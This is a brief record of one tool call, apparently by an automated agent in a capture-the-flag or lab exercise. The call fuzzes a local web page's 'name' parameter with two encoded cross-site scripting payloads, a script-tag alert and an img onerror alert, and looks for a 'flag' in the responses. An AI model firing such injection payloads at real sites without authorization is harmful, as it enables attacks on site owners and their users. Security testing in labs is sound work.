# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"flag","max-requests":2,"url":"http://127.0.0.1:32810/page?name={{urlescape({{params(payload)}})}}","variables":{"payload":["\u0026lt;script\u0026gt;alert(\u0026#39;XSS\u0026#39;)\u0026lt;/script\u0026gt;","\u0026lt;img src=x onerror=\u0026quot;alert(\u0026#39;XSS\u0026#39;)\u0026quot;\u0026gt;"]}},"identifier":"xss_entity_script_tag"}
```

